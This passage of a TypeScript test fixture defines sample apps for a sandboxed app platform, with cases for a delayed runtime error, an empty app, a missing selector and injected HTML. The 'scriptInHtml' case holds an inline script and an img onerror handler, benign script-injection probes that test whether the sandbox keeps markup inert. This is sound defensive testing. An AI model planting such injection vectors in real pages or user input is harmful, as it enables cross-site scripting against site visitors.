  lateError: reportApp('lateError', `setTimeout(() => { nope.nope(); }, 200);`),
  empty: app('empty', { html: '', js: '', initialState: { x: 0 }, stateSchema: [num('x', 0, 1)] }),
  missingSelector: reportApp('missingSelector', ``, { requiredSelectors: ['#does-not-exist'] }),
  scriptInHtml: app('scriptInHtml', { html: `<div id="t">inert</div><script>document.getElementById('t').textContent='EXECUTED'</script><img src="x" onerror="document.getElementById('t').textContent='ONERROR'">`,
    js: `setTimeout(() => Mindcrafti.state.set({ report: Mindcrafti.root.querySelector('#t').textContent }), 400);`, initialState: { report: '' }, stateSchema: [str('report', 100)] }),
} satisfies Record<string, AppSource>;
